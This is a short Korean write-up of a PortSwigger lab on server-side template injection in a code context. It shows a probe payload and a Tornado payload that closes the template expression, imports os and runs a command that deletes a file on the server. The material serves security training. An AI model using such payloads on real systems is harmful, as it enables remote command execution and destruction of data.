# 기본 서버 측 템플릿 인젝션 (코드 컨텍스트)

- 원문: [Lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

코드 컨텍스트(이미 표현식 안)에서 SSTI. 표현식을 탈출해야 한다.

## 풀이

blog author 표시 값이 템플릿 코드에 들어간다. 기존 구문을 닫고 주입.

```
user.name}}{{7*7}}        (엔진에 맞게 조정)
```

Python(Tornado)류면:

```
}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

## 포인트

- 먼저 엔진을 식별하고, 열린 표현식/문장을 닫은 뒤 주입.
